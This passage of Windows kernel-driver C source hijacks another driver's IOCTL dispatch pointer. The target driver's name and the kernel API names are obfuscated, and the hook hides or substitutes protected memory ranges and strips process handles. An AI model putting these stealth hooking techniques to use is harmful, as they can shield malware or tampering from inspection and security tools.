            if (InterlockedCompareExchange(&g_ocean_phys_wanted, 0, 0) > 0 && KeGetCurrentIrql() == PASSIVE_LEVEL) {
                InterlockedIncrement(&g_ocean_phys_on_demand);
                OceanRefreshPhys();
            }
            if (OceanPhysOverlaps(req.Address, req.Size)) {
                if (code == OCEAN_GR_IOCTL_PHYS_WRITE) {
                    InterlockedIncrement(&g_ocean_phys_writes_blocked);
                    return OceanCompleteIrp(Irp, STATUS_SUCCESS);
                }
                InterlockedIncrement(&g_ocean_phys_reads_scrubbed);
                NTSTATUS status = original(DeviceObject, Irp);
                OceanPhysScrubRead(&req);
                return status;
            }
            break;
        }
        case OCEAN_GR_IOCTL_INDIRECT: {
            InterlockedIncrement(&g_ocean_helper_ioctls);
            if (sysbuf != NULL && inlen >= sizeof(ULONGLONG)) {
                ULONGLONG addr = *(PULONGLONG)sysbuf;
                if (addr != 0 && OceanRangeOverlaps(addr, 1)) {
                    InterlockedIncrement(&g_ocean_helper_blocks);
                    return OceanCompleteIrp(Irp, STATUS_UNSUCCESSFUL);
                }
            }
            break;
        }
        case OCEAN_GR_IOCTL_TARGET_ALLOC:
        case OCEAN_GR_IOCTL_TARGET_PROTECT: {
            InterlockedIncrement(&g_ocean_helper_ioctls);
            if (sysbuf != NULL && inlen >= 0x18) {
                PUCHAR b = (PUCHAR)sysbuf;
                ULONGLONG base = *(PULONGLONG)(b + 8);
                ULONGLONG size = *(PULONGLONG)(b + 0x10);
                if (base != 0 && size != 0 && OceanRangeOverlaps(base, size)) {
                    InterlockedIncrement(&g_ocean_helper_blocks);
                    return OceanCompleteIrp(Irp, STATUS_UNSUCCESSFUL);
                }
            }
            break;
        }
        case OCEAN_GR_IOCTL_TARGET_QUERY: {
            InterlockedIncrement(&g_ocean_helper_ioctls);
            if (sysbuf != NULL && inlen >= 0x10) {
                ULONGLONG base = *(PULONGLONG)((PUCHAR)sysbuf + 8);
                if (base != 0 && OceanRangeOverlaps(base, 1)) {
                    InterlockedIncrement(&g_ocean_helper_blocks);
                    return OceanCompleteIrp(Irp, STATUS_UNSUCCESSFUL);
                }
            }
            break;
        }
        default:
            InterlockedIncrement(&g_ocean_other_ioctls);
            InterlockedExchange(&g_ocean_last_other_ioctl, (LONG)code);
            break;
        }
    }
    return original(DeviceObject, Irp);
}

// Caller holds g_ocean_hook_mutex. No object references are held across polls: the file object
// returned by IoGetDeviceObjectPointer is released immediately after each probe, so a stopping
// OceanGraper can unload without our reference later dispatching CLOSE into unloaded code.
static VOID OceanUnhookLocked(VOID) {
    PDRIVER_OBJECT drv = g_ocean_driver;
    PDRIVER_DISPATCH original = g_ocean_orig_dispatch;
    if (drv != NULL && original != NULL) {
        // Restore only when our hook is still the installed handler (driver may have reloaded).
        InterlockedCompareExchangePointer((PVOID*)&drv->MajorFunction[IRP_MJ_DEVICE_CONTROL],
                                          (PVOID)original, (PVOID)OceanDispatchHook);
    }
    g_ocean_driver = NULL;
    g_ocean_orig_dispatch = NULL;
    InterlockedExchange(&g_ocean_hooked, 0);
}

static VOID OceanTryHook(VOID) {
    if (g_ocean_get_dev == NULL) return;
    ULONG name_count = RTL_NUMBER_OF(g_ocean_device_names);
    ULONG first = (ULONG)InterlockedCompareExchange(&g_ocean_name_index, 0, 0);
    if (first >= name_count) first = 0;

    WCHAR namebuf[32];
    UNICODE_STRING devname;
    PFILE_OBJECT file = NULL;
    PDEVICE_OBJECT dev = NULL;
    NTSTATUS status = STATUS_OBJECT_NAME_NOT_FOUND;
    ULONG hit = name_count;
    for (ULONG n = 0; n < name_count; n++) {
        ULONG idx = (first + n) % name_count;
        OceanDecodeEncodedName(g_ocean_device_names[idx], namebuf, RTL_NUMBER_OF(namebuf));
        RtlInitUnicodeString(&devname, namebuf);
        file = NULL;
        dev = NULL;
        status = g_ocean_get_dev(&devname, FILE_READ_DATA, &file, &dev);
        if (NT_SUCCESS(status) && dev != NULL && file != NULL) {
            hit = idx;
            break;
        }
        if (file != NULL) {
            ObDereferenceObject(file);
            file = NULL;
        }
        dev = NULL;
    }
    if (hit == name_count) {
        InterlockedExchange(&g_ocean_last_status, (LONG)status);
        if (file != NULL) ObDereferenceObject(file);
        InterlockedExchange(&g_ocean_device_present, 0);
        // Four consecutive misses (~32 ms at the 8 ms poll): the device is gone (driver
        // stopped/unloaded). Drop the stale hook state so a reloaded driver gets a fresh hook and
        // a stopping driver can unload.
        if (InterlockedIncrement(&g_ocean_miss_count) >= 4 && InterlockedCompareExchange(&g_ocean_hooked, 0, 0) != 0) {
            InterlockedExchange(&g_ocean_miss_count, 0);
            KeWaitForSingleObject(&g_ocean_hook_mutex, Executive, KernelMode, FALSE, NULL);
            if (InterlockedCompareExchange(&g_ocean_hooked, 0, 0) != 0) {
                g_ocean_driver = NULL;
                g_ocean_orig_dispatch = NULL;
                InterlockedExchange(&g_ocean_hooked, 0);
            }
            KeReleaseMutex(&g_ocean_hook_mutex, FALSE);
        }
        return;
    }
    InterlockedExchange(&g_ocean_name_index, (LONG)hit);
    InterlockedExchange(&g_ocean_last_status, 0);
    InterlockedExchange(&g_ocean_miss_count, 0);
    InterlockedExchange(&g_ocean_device_present, 1);

    PDRIVER_OBJECT drv = dev->DriverObject;

    KeWaitForSingleObject(&g_ocean_hook_mutex, Executive, KernelMode, FALSE, NULL);
    if (drv == NULL) {
        KeReleaseMutex(&g_ocean_hook_mutex, FALSE);
        ObDereferenceObject(file);
        return;
    }
    if (g_ocean_hooked && g_ocean_driver == drv &&
        drv->MajorFunction[IRP_MJ_DEVICE_CONTROL] == OceanDispatchHook) {
        KeReleaseMutex(&g_ocean_hook_mutex, FALSE);
        ObDereferenceObject(file);                       // already hooked on this driver
        return;
    }

    // Different driver object (first hook or OceanGraper reloaded): install on the live dispatch
    // slot. Data-pointer swap only; no code patching. The file reference is released right after
    // the swap; while hooked, the loaded driver's DRIVER_OBJECT stays valid.
    g_ocean_driver = drv;
    g_ocean_orig_dispatch = drv->MajorFunction[IRP_MJ_DEVICE_CONTROL];
    InterlockedExchangePointer((PVOID*)&drv->MajorFunction[IRP_MJ_DEVICE_CONTROL], (PVOID)OceanDispatchHook);
    InterlockedExchange(&g_ocean_hooked, 1);
    InterlockedIncrement(&g_ocean_hook_installs);
    KeReleaseMutex(&g_ocean_hook_mutex, FALSE);
    ObDereferenceObject(file);
    VDBG0("OceanGraper dispatch hooked");
}

// Load-image notify: fires when a kernel driver image (ProcessId == NULL) is mapped, before its
// DriverEntry runs. OceanGraper's device does not exist yet at that point, so signal the load
// worker to poll every ~100 us until the device appears and the dispatch is hooked. StartService
// cannot return until DriverEntry completes, so the hook is installed before the client can open
// its first handle. The timer guard remains as a fallback for any load the notify misses.
static VOID OceanLoadImageNotify(PUNICODE_STRING FullImageName, HANDLE ProcessId, PIMAGE_INFO ImageInfo) {
    UNREFERENCED_PARAMETER(FullImageName);
    UNREFERENCED_PARAMETER(ImageInfo);
    if (ProcessId != NULL) return;                       // user-mode image, not a kernel driver
    if (InterlockedCompareExchange(&g_ocean_stop, 0, 0) != 0) return;
    if (InterlockedCompareExchange(&g_ocean_guard_started, 0, 0) == 0) return;
    // Once hooked on a live device, only a re-load of the target matters. Unrelated driver loads
    // would otherwise spin the worker and hammer the device name with open probes.
    if (InterlockedCompareExchange(&g_ocean_hooked, 0, 0) != 0 &&
        InterlockedCompareExchange(&g_ocean_device_present, 0, 0) != 0) {
        BOOLEAN target = FALSE;
        if (FullImageName != NULL && FullImageName->Buffer != NULL && FullImageName->Length >= 16) {
            static const WCHAR leaf[] = L"oceangraper.sys";
            USHORT chars = FullImageName->Length / sizeof(WCHAR);
            USHORT leaf_start = chars;
            while (leaf_start > 0 && FullImageName->Buffer[leaf_start - 1] != L'\\' && FullImageName->Buffer[leaf_start - 1] != L'/') leaf_start--;
            if (chars - leaf_start == 15) {
                target = TRUE;
                for (ULONG i = 0; i < 15; i++) {
                    WCHAR c = FullImageName->Buffer[leaf_start + i];
                    if (c >= L'A' && c <= L'Z') c = (WCHAR)(c + (L'a' - L'A'));
                    if (c != leaf[i]) { target = FALSE; break; }
                }
            }
        }
        if (!target) return;
    }
    InterlockedIncrement(&g_ocean_load_seq);
    InterlockedIncrement(&g_ocean_load_notifies);
    KeSetEvent(&g_ocean_load_event, IO_NO_INCREMENT, FALSE);
}

// Dedicated load worker. Waits on the notify event, then tight-polls OceanTryHook for up to
// 500 ms after each kernel image load (covers the gap between image map and device creation).
// Boosted above normal threads and stalled only 20 us between probes so it wins the race against
// any caller that opens the device the instant DriverEntry's IoCreateDevice returns.
static VOID OceanLoadThread(PVOID Context) {
    UNREFERENCED_PARAMETER(Context);
    KeSetPriorityThread(KeGetCurrentThread(), HIGH_PRIORITY);
    LARGE_INTEGER slice;
    slice.QuadPart = -200LL * 10000;                     // 200 ms stop-check slice
    LONG seen = 0;
    for (;;) {
        if (InterlockedCompareExchange(&g_ocean_stop, 0, 0) != 0) break;
        LONG seq = InterlockedCompareExchange(&g_ocean_load_seq, 0, 0);
        if (seq != seen) {
            seen = seq;
            LARGE_INTEGER freq;
            LARGE_INTEGER t0 = KeQueryPerformanceCounter(&freq);
            LARGE_INTEGER budget;
            budget.QuadPart = freq.QuadPart / 2;          // 500 ms cap
            for (;;) {
                if (InterlockedCompareExchange(&g_ocean_stop, 0, 0) != 0) break;
                InterlockedIncrement(&g_ocean_load_polls);
                OceanTryHook();
                if (InterlockedCompareExchange(&g_ocean_hooked, 0, 0) != 0 &&
                    InterlockedCompareExchange(&g_ocean_device_present, 0, 0) != 0) break;
                LARGE_INTEGER now = KeQueryPerformanceCounter(NULL);
                if (now.QuadPart - t0.QuadPart >= budget.QuadPart) break;
                YieldProcessor();                            // no sleep: back-to-back probes
            }
            continue;
        }
        NTSTATUS wait = KeWaitForSingleObject(&g_ocean_load_event, Executive, KernelMode, FALSE, &slice);
        if (wait != STATUS_TIMEOUT) KeResetEvent(&g_ocean_load_event);
    }
    PsTerminateSystemThread(STATUS_SUCCESS);
}

static VOID OceanGuardWork(PDEVICE_OBJECT DeviceObject, PVOID Context) {
    UNREFERENCED_PARAMETER(DeviceObject);
    UNREFERENCED_PARAMETER(Context);
    InterlockedExchange(&g_ocean_work_running, 1);
    if (InterlockedCompareExchange(&g_ocean_stop, 0, 0) == 0) {
        OceanTryHook();
        if ((InterlockedIncrement(&g_ocean_poll_counter) % OCEAN_PHYS_REFRESH_POLLS) == 0) {
            OceanRefreshPhys();
        }
    }
    InterlockedExchange(&g_ocean_work_running, 0);
    InterlockedExchange(&g_ocean_work_queued, 0);
}

static VOID OceanGuardDpc(PKDPC Dpc, PVOID Context, PVOID SystemArgument1, PVOID SystemArgument2) {
    UNREFERENCED_PARAMETER(Dpc);
    UNREFERENCED_PARAMETER(Context);
    UNREFERENCED_PARAMETER(SystemArgument1);
    UNREFERENCED_PARAMETER(SystemArgument2);
    if (InterlockedCompareExchange(&g_ocean_stop, 0, 0) != 0) return;
    PIO_WORKITEM wi = g_ocean_work_item;
    if (wi == NULL) return;
    if (InterlockedExchange(&g_ocean_work_queued, 1) != 0) return;
    IoQueueWorkItem(wi, OceanGuardWork, DelayedWorkQueue, NULL);
}

static VOID OceanStartGuard(VOID) {
    KeInitializeSpinLock(&g_ocean_range_lock);
    KeInitializeMutex(&g_ocean_hook_mutex, 0);
    KeInitializeMutex(&g_ocean_phys_mutex, 0);
    RtlZeroMemory(g_ocean_ranges, sizeof(g_ocean_ranges));
    RtlZeroMemory(g_ocean_shadow, sizeof(g_ocean_shadow));
    RtlZeroMemory(g_ocean_phys, sizeof(g_ocean_phys));
    g_ocean_phys_count = 0;
    g_ocean_phys_missed = 0;
    g_ocean_get_dev = (OCEAN_GET_DEVICE_OBJECT_POINTER)ShroudResolveEncoded(g_ocean_encoded_get_dev,
                                                                             sizeof(g_ocean_encoded_get_dev));
    if (g_ocean_get_dev == NULL) {
        VDBG0("IoGetDeviceObjectPointer unresolved; OceanGraper hook disabled");
        return;
    }
    InterlockedExchange(&g_ocean_get_dev_ok, 1);
    if (g_device_object == NULL) return;
    g_ocean_work_item = IoAllocateWorkItem(g_device_object);
    if (g_ocean_work_item == NULL) {
        VDBG0("IoAllocateWorkItem failed; OceanGraper hook disabled");
        return;
    }
    KeInitializeTimer(&g_ocean_timer);
    KeInitializeDpc(&g_ocean_dpc, OceanGuardDpc, NULL);
    KeInitializeEvent(&g_ocean_load_event, NotificationEvent, FALSE);
    InterlockedExchange(&g_ocean_load_seq, 0);
    g_ocean_set_load_notify = (OCEAN_SET_LOAD_NOTIFY)ShroudResolveEncoded(g_ocean_encoded_set_load_notify,
                                                                          sizeof(g_ocean_encoded_set_load_notify));
    g_ocean_remove_load_notify = (OCEAN_REMOVE_LOAD_NOTIFY)ShroudResolveEncoded(g_ocean_encoded_remove_load_notify,
                                                                                sizeof(g_ocean_encoded_remove_load_notify));
    InterlockedExchange(&g_ocean_guard_started, 1);
    HANDLE thread_handle = NULL;
    NTSTATUS thread_status = PsCreateSystemThread(&thread_handle, THREAD_ALL_ACCESS, NULL, NULL, NULL,
                                                  OceanLoadThread, NULL);
    if (NT_SUCCESS(thread_status) && thread_handle != NULL) {
        ObReferenceObjectByHandle(thread_handle, THREAD_ALL_ACCESS, *PsThreadType, KernelMode,
                                  (PVOID*)&g_ocean_load_thread, NULL);
        ZwClose(thread_handle);
    } else {
        VDBG("load worker create failed status=0x%08lX", (ULONG)thread_status);
    }
    if (g_ocean_set_load_notify != NULL && g_ocean_remove_load_notify != NULL) {
        NTSTATUS notify_status = g_ocean_set_load_notify((PVOID)OceanLoadImageNotify);
        if (NT_SUCCESS(notify_status)) InterlockedExchange(&g_ocean_load_notify_ok, 1);
        else VDBG("load image notify register failed status=0x%08lX", (ULONG)notify_status);
    }
    LARGE_INTEGER due;
    due.QuadPart = -10000LL;                             // first fire in 1 ms
    KeSetTimerEx(&g_ocean_timer, due, OCEAN_HOOK_POLL_MS, &g_ocean_dpc);
    OceanTryHook();                                      // install synchronously when already loaded
}

static VOID OceanStopGuard(VOID) {
    InterlockedExchange(&g_ocean_stop, 1);
    if (InterlockedCompareExchange(&g_ocean_guard_started, 0, 0) != 0) {
        if (InterlockedExchange(&g_ocean_load_notify_ok, 0) != 0 && g_ocean_remove_load_notify != NULL) {
            g_ocean_remove_load_notify((PVOID)OceanLoadImageNotify);
        }
        KeCancelTimer(&g_ocean_timer);
        KeFlushQueuedDpcs();
        KeSetEvent(&g_ocean_load_event, IO_NO_INCREMENT, FALSE);
        PETHREAD load_thread = (PETHREAD)InterlockedExchangePointer((PVOID*)&g_ocean_load_thread, NULL);
        if (load_thread != NULL) {
            KeWaitForSingleObject(load_thread, Executive, KernelMode, FALSE, NULL);
            ObDereferenceObject(load_thread);
        }
        LARGE_INTEGER interval;
        interval.QuadPart = -10000LL;                    // 1 ms
        for (ULONG spins = 0; spins < 10000; spins++) {
            if (InterlockedCompareExchange(&g_ocean_work_running, 0, 0) == 0 &&
                InterlockedCompareExchange(&g_ocean_work_queued, 0, 0) == 0) break;
            KeDelayExecutionThread(KernelMode, FALSE, &interval);
        }
        PIO_WORKITEM wi = g_ocean_work_item;
        g_ocean_work_item = NULL;
        if (wi != NULL) IoFreeWorkItem(wi);
        InterlockedExchange(&g_ocean_guard_started, 0);
    }
    KeWaitForSingleObject(&g_ocean_hook_mutex, Executive, KernelMode, FALSE, NULL);
    OceanUnhookLocked();
    KeReleaseMutex(&g_ocean_hook_mutex, FALSE);
    OceanClearRanges();
    OceanClearProtected();
}

// Rebuild the secret-page physical map from every armed range that carries a ProcessId.
// Serialized by g_ocean_phys_mutex; runs at PASSIVE (work item or control IOCTL).
static VOID OceanRefreshPhys(VOID) {
    KeWaitForSingleObject(&g_ocean_phys_mutex, Executive, KernelMode, FALSE, NULL);
    OCEAN_PHYS_SNAPSHOT snap[OCEAN_MAX_RANGES];
    ULONG snap_count = 0;
    KIRQL irql;
    KeAcquireSpinLock(&g_ocean_range_lock, &irql);
    for (ULONG i = 0; i < OCEAN_MAX_RANGES; i++) {
        if (!g_ocean_ranges[i].InUse || g_ocean_ranges[i].ProcessId == 0) continue;
        snap[snap_count].Index = i;
        snap[snap_count].ProcessId = g_ocean_ranges[i].ProcessId;
        snap[snap_count].Base = g_ocean_ranges[i].Base;
        snap[snap_count].Size = g_ocean_ranges[i].Size;
        snap_count++;
    }
    KeReleaseSpinLock(&g_ocean_range_lock, irql);

    ULONG out = 0;
    ULONG missed = 0;
    for (ULONG s = 0; s < snap_count; s++) {
        if (snap[s].Size == 0) continue;
        PEPROCESS proc = NULL;
        if (!NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)snap[s].ProcessId, &proc)) || proc == NULL) {
            ULONGLONG pages = (snap[s].Size + 0xFFFULL) / 0x1000ULL;
            missed += (pages > 0xFFFFFFFFULL) ? 0xFFFFFFFFu : (ULONG)pages;
            continue;
        }
        KAPC_STATE apc;
        KeStackAttachProcess(proc, &apc);
        ULONGLONG va = snap[s].Base & ~0xFFFULL;
        ULONGLONG end = snap[s].Base + snap[s].Size;
        if (end < snap[s].Base) end = ~0ULL;
        while (va < end && out < OCEAN_MAX_PHYS_PAGES) {
            PHYSICAL_ADDRESS pa = MmGetPhysicalAddress((PVOID)(ULONG_PTR)va);
            if (pa.QuadPart != 0) {
                g_ocean_phys_scratch[out].PhysBase = (ULONGLONG)pa.QuadPart & ~0xFFFULL;
                g_ocean_phys_scratch[out].RangeBase = snap[s].Base;
                g_ocean_phys_scratch[out].RangeOffset = (LONGLONG)va - (LONGLONG)snap[s].Base;
                g_ocean_phys_scratch[out].RangeIndex = snap[s].Index;
                g_ocean_phys_scratch[out].Reserved = 0;
                out++;
            } else {
                missed++;
            }
            ULONGLONG next = va + 0x1000;
            if (next <= va) break;
            va = next;
        }
        KeUnstackDetachProcess(&apc);
        ObDereferenceObject(proc);
    }

    KeAcquireSpinLock(&g_ocean_range_lock, &irql);
    if (out > 0) RtlCopyMemory(g_ocean_phys, g_ocean_phys_scratch, out * sizeof(OCEAN_PHYS_ENTRY));
    g_ocean_phys_count = out;
    g_ocean_phys_missed = missed;
    KeReleaseSpinLock(&g_ocean_range_lock, irql);
    KeReleaseMutex(&g_ocean_phys_mutex, FALSE);
}

// Caller holds g_ocean_range_lock.
static VOID OceanDropPhysForSlotLocked(ULONG Slot) {
    ULONG w = 0;
    for (ULONG r = 0; r < g_ocean_phys_count; r++) {
        if (g_ocean_phys[r].RangeIndex == Slot) continue;
        if (w != r) g_ocean_phys[w] = g_ocean_phys[r];
        w++;
    }
    g_ocean_phys_count = w;
}

// Caller holds g_ocean_range_lock. Number of armed ranges that mirror into the physical map.
static VOID OceanRecomputePhysWantedLocked(VOID) {
    LONG n = 0;
    for (ULONG i = 0; i < OCEAN_MAX_RANGES; i++) {
        if (g_ocean_ranges[i].InUse && g_ocean_ranges[i].ProcessId != 0) n++;
    }
    InterlockedExchange(&g_ocean_phys_wanted, n);
}

static NTSTATUS OceanAddRange(const OCEAN_RANGE_REQUEST* Request) {
    if (Request == NULL || Request->Base == 0 || Request->Size == 0) return STATUS_INVALID_PARAMETER;
    if (Request->Base + Request->Size < Request->Base) return STATUS_INVALID_PARAMETER;
    KIRQL irql;
    NTSTATUS status = STATUS_INSUFFICIENT_RESOURCES;
    BOOLEAN need_refresh = FALSE;
    KeAcquireSpinLock(&g_ocean_range_lock, &irql);
    // Re-arming the same base replaces the window; otherwise take the first free slot.
    for (ULONG i = 0; i < OCEAN_MAX_RANGES; i++) {
        if (g_ocean_ranges[i].InUse && g_ocean_ranges[i].Base == Request->Base) {
            g_ocean_ranges[i].Size = Request->Size;
            g_ocean_ranges[i].Flags = Request->Flags;
            g_ocean_ranges[i].ProcessId = Request->ProcessId;
            OceanDropPhysForSlotLocked(i);
            need_refresh = (Request->ProcessId != 0);
            status = STATUS_SUCCESS;
            break;
        }
    }
    if (status != STATUS_SUCCESS) {
        for (ULONG i = 0; i < OCEAN_MAX_RANGES; i++) {
            if (!g_ocean_ranges[i].InUse) {
                g_ocean_ranges[i].Base = Request->Base;
                g_ocean_ranges[i].Size = Request->Size;
                g_ocean_ranges[i].Flags = Request->Flags;
                g_ocean_ranges[i].ProcessId = Request->ProcessId;
                g_ocean_ranges[i].ShadowLen = 0;
                g_ocean_ranges[i].PhysPages = 0;
                g_ocean_ranges[i].InUse = 1;
                OceanDropPhysForSlotLocked(i);
                need_refresh = (Request->ProcessId != 0);
                status = STATUS_SUCCESS;
                break;
            }
        }
    }
    if (status == STATUS_SUCCESS) OceanRecomputePhysWantedLocked();
    KeReleaseSpinLock(&g_ocean_range_lock, irql);
    if (status == STATUS_SUCCESS && need_refresh) OceanRefreshPhys();
    return status;
}

static NTSTATUS OceanDelRange(const OCEAN_RANGE_REQUEST* Request) {
    if (Request == NULL || Request->Base == 0) return STATUS_INVALID_PARAMETER;
    KIRQL irql;
    PUCHAR shadow = NULL;
    BOOLEAN removed = FALSE;
    KeAcquireSpinLock(&g_ocean_range_lock, &irql);
    for (ULONG i = 0; i < OCEAN_MAX_RANGES; i++) {
        if (g_ocean_ranges[i].InUse && g_ocean_ranges[i].Base == Request->Base) {
            shadow = g_ocean_shadow[i];
            g_ocean_shadow[i] = NULL;
            if (shadow != NULL) InterlockedAdd(&g_ocean_shadow_bytes, -(LONG)g_ocean_ranges[i].ShadowLen);
            g_ocean_ranges[i].InUse = 0;
            g_ocean_ranges[i].Base = 0;
            g_ocean_ranges[i].Size = 0;
            g_ocean_ranges[i].ShadowLen = 0;
            g_ocean_ranges[i].PhysPages = 0;
            g_ocean_ranges[i].ProcessId = 0;
            OceanDropPhysForSlotLocked(i);
            OceanRecomputePhysWantedLocked();
            removed = TRUE;
            break;
        }
    }
    KeReleaseSpinLock(&g_ocean_range_lock, irql);
    if (shadow != NULL) ExFreePoolWithTag(shadow, g_pool_tag);
    return removed ? STATUS_SUCCESS : STATUS_NOT_FOUND;
}

static VOID OceanClearRanges(VOID) {
    PUCHAR shadows[OCEAN_MAX_RANGES];
    ULONG shadow_count = 0;
    KIRQL irql;
    KeAcquireSpinLock(&g_ocean_range_lock, &irql);
    for (ULONG i = 0; i < OCEAN_MAX_RANGES; i++) {
        if (g_ocean_shadow[i] != NULL) {
            shadows[shadow_count++] = g_ocean_shadow[i];
            g_ocean_shadow[i] = NULL;
        }
    }
    RtlZeroMemory(g_ocean_ranges, sizeof(g_ocean_ranges));
    g_ocean_phys_count = 0;
    g_ocean_phys_missed = 0;
    InterlockedExchange(&g_ocean_phys_wanted, 0);
    InterlockedExchange(&g_ocean_shadow_bytes, 0);
    KeReleaseSpinLock(&g_ocean_range_lock, irql);
    for (ULONG i = 0; i < shadow_count; i++) ExFreePoolWithTag(shadows[i], g_pool_tag);
}

static NTSTATUS OceanSetShadow(POCEAN_SHADOW_REQUEST Request, ULONG InputLength) {
    if (Request == NULL || Request->Size == 0) return STATUS_INVALID_PARAMETER;
    if (Request->Size > OCEAN_MAX_SHADOW_BYTES) return STATUS_INVALID_PARAMETER;
    if (InputLength < sizeof(OCEAN_SHADOW_REQUEST) ||
        InputLength - sizeof(OCEAN_SHADOW_REQUEST) < Request->Size) {
        return STATUS_INFO_LENGTH_MISMATCH;
    }
    PUCHAR copy = (PUCHAR)ExAllocatePool2(POOL_FLAG_NON_PAGED, Request->Size, g_pool_tag);
    if (copy == NULL) return STATUS_INSUFFICIENT_RESOURCES;
    RtlCopyMemory(copy, (PUCHAR)Request + sizeof(OCEAN_SHADOW_REQUEST), Request->Size);

    KIRQL irql;
    NTSTATUS status = STATUS_NOT_FOUND;
    PUCHAR old = NULL;
    KeAcquireSpinLock(&g_ocean_range_lock, &irql);
    for (ULONG i = 0; i < OCEAN_MAX_RANGES; i++) {
        if (!g_ocean_ranges[i].InUse || g_ocean_ranges[i].Base != Request->Base) continue;
        if (Request->Size > g_ocean_ranges[i].Size) {
            status = STATUS_INVALID_PARAMETER;
            break;
        }
        LONG used = InterlockedCompareExchange(&g_ocean_shadow_bytes, 0, 0);
        LONG after = used - (LONG)g_ocean_ranges[i].ShadowLen + (LONG)Request->Size;
        if (after > (LONG)OCEAN_MAX_SHADOW_BYTES) {
            status = STATUS_INSUFFICIENT_RESOURCES;
            break;
        }
        old = g_ocean_shadow[i];
        g_ocean_shadow[i] = copy;
        g_ocean_ranges[i].ShadowLen = Request->Size;
        InterlockedExchange(&g_ocean_shadow_bytes, after);
        status = STATUS_SUCCESS;
        break;
    }
    KeReleaseSpinLock(&g_ocean_range_lock, irql);
    if (status != STATUS_SUCCESS) {
        ExFreePoolWithTag(copy, g_pool_tag);
    } else if (old != NULL) {
        ExFreePoolWithTag(old, g_pool_tag);
    }
    return status;
}

static NTSTATUS OceanPhysQuery(POCEAN_PHYS_QUERY Query) {
    if (Query == NULL || Query->ProcessId == 0) return STATUS_INVALID_PARAMETER;
    PEPROCESS proc = NULL;
    NTSTATUS st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)Query->ProcessId, &proc);
    if (!NT_SUCCESS(st)) return st;
    KAPC_STATE apc;
    KeStackAttachProcess(proc, &apc);
    PHYSICAL_ADDRESS pa = MmGetPhysicalAddress((PVOID)(ULONG_PTR)Query->VirtualAddress);
    KeUnstackDetachProcess(&apc);
    ObDereferenceObject(proc);
    Query->Reserved = 0;
    Query->PhysicalAddress = (ULONGLONG)pa.QuadPart;
    return (pa.QuadPart != 0) ? STATUS_SUCCESS : STATUS_NOT_FOUND;
}

static NTSTATUS OceanProtectPid(ULONG ProcessId) {
    if (ProcessId <= 4) return STATUS_INVALID_PARAMETER;
    PEPROCESS proc = NULL;
    NTSTATUS st = PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)ProcessId, &proc);
    if (!NT_SUCCESS(st)) return st;
    KIRQL irql;
    KeAcquireSpinLock(&g_ocean_protect_lock, &irql);
    BOOLEAN already = FALSE;
    LONG free_slot = -1;
    for (ULONG i = 0; i < SHROUD_MAX_PROTECTED; i++) {
        if (g_ocean_protected[i].InUse && g_ocean_protected[i].ProcessId == ProcessId) { already = TRUE; break; }
        if (!g_ocean_protected[i].InUse && free_slot < 0) free_slot = (LONG)i;
    }
    if (already) {
        KeReleaseSpinLock(&g_ocean_protect_lock, irql);
        ObDereferenceObject(proc);
        return STATUS_SUCCESS;
    }
    if (free_slot < 0) {
        KeReleaseSpinLock(&g_ocean_protect_lock, irql);
        ObDereferenceObject(proc);
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    g_ocean_protected[free_slot].Process = proc;
    g_ocean_protected[free_slot].ProcessId = ProcessId;
    g_ocean_protected[free_slot].InUse = 1;
    KeReleaseSpinLock(&g_ocean_protect_lock, irql);
    return STATUS_SUCCESS;
}

static NTSTATUS OceanUnprotectPid(ULONG ProcessId) {
    PEPROCESS proc = NULL;
    KIRQL irql;
    KeAcquireSpinLock(&g_ocean_protect_lock, &irql);
    for (ULONG i = 0; i < SHROUD_MAX_PROTECTED; i++) {
        if (g_ocean_protected[i].InUse && g_ocean_protected[i].ProcessId == ProcessId) {
            proc = g_ocean_protected[i].Process;
            g_ocean_protected[i].Process = NULL;
            g_ocean_protected[i].ProcessId = 0;
            g_ocean_protected[i].InUse = 0;
            break;
        }
    }
    KeReleaseSpinLock(&g_ocean_protect_lock, irql);
    if (proc == NULL) return STATUS_NOT_FOUND;
    ObDereferenceObject(proc);
    return STATUS_SUCCESS;
}

static NTSTATUS OceanAllowPid(ULONG ProcessId) {
    if (ProcessId == 0) return STATUS_INVALID_PARAMETER;
    KIRQL irql;
    KeAcquireSpinLock(&g_ocean_protect_lock, &irql);
    for (ULONG i = 0; i < g_ocean_allowed_count; i++) {
        if (g_ocean_allowed[i] == ProcessId) {
            KeReleaseSpinLock(&g_ocean_protect_lock, irql);
            return STATUS_SUCCESS;
        }
    }
    if (g_ocean_allowed_count >= SHROUD_MAX_ALLOWED) {
        KeReleaseSpinLock(&g_ocean_protect_lock, irql);
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    g_ocean_allowed[g_ocean_allowed_count++] = ProcessId;
    KeReleaseSpinLock(&g_ocean_protect_lock, irql);
    return STATUS_SUCCESS;
}

static VOID OceanClearAllowed(VOID) {
    KIRQL irql;
    KeAcquireSpinLock(&g_ocean_protect_lock, &irql);
    g_ocean_allowed_count = 0;
    KeReleaseSpinLock(&g_ocean_protect_lock, irql);
}

static VOID OceanClearProtected(VOID) {
    PEPROCESS procs[SHROUD_MAX_PROTECTED];
    ULONG count = 0;
    KIRQL irql;
    KeAcquireSpinLock(&g_ocean_protect_lock, &irql);
    for (ULONG i = 0; i < SHROUD_MAX_PROTECTED; i++) {
        if (g_ocean_protected[i].InUse && g_ocean_protected[i].Process != NULL) {
            procs[count++] = g_ocean_protected[i].Process;
        }
        g_ocean_protected[i].Process = NULL;
        g_ocean_protected[i].ProcessId = 0;
        g_ocean_protected[i].InUse = 0;
    }
    g_ocean_allowed_count = 0;
    KeReleaseSpinLock(&g_ocean_protect_lock, irql);
    for (ULONG i = 0; i < count; i++) ObDereferenceObject(procs[i]);
}

// Called from ShroudPreOperation (SHROUD_PROTECT_HANDLES): TRUE when Target is a protected host
// process and the caller PID is not on the allow list.
static BOOLEAN OceanShouldStripHandle(PEPROCESS Target) {
    BOOLEAN strip = FALSE;
    KIRQL irql;
    KeAcquireSpinLock(&g_ocean_protect_lock, &irql);
    BOOLEAN found = FALSE;
    for (ULONG i = 0; i < SHROUD_MAX_PROTECTED; i++) {
        if (g_ocean_protected[i].InUse && g_ocean_protected[i].Process == Target) { found = TRUE; break; }
    }
    if (found) {
        ULONG caller = (ULONG)(ULONG_PTR)PsGetCurrentProcessId();
        strip = TRUE;
        for (ULONG i = 0; i < g_ocean_allowed_count; i++) {
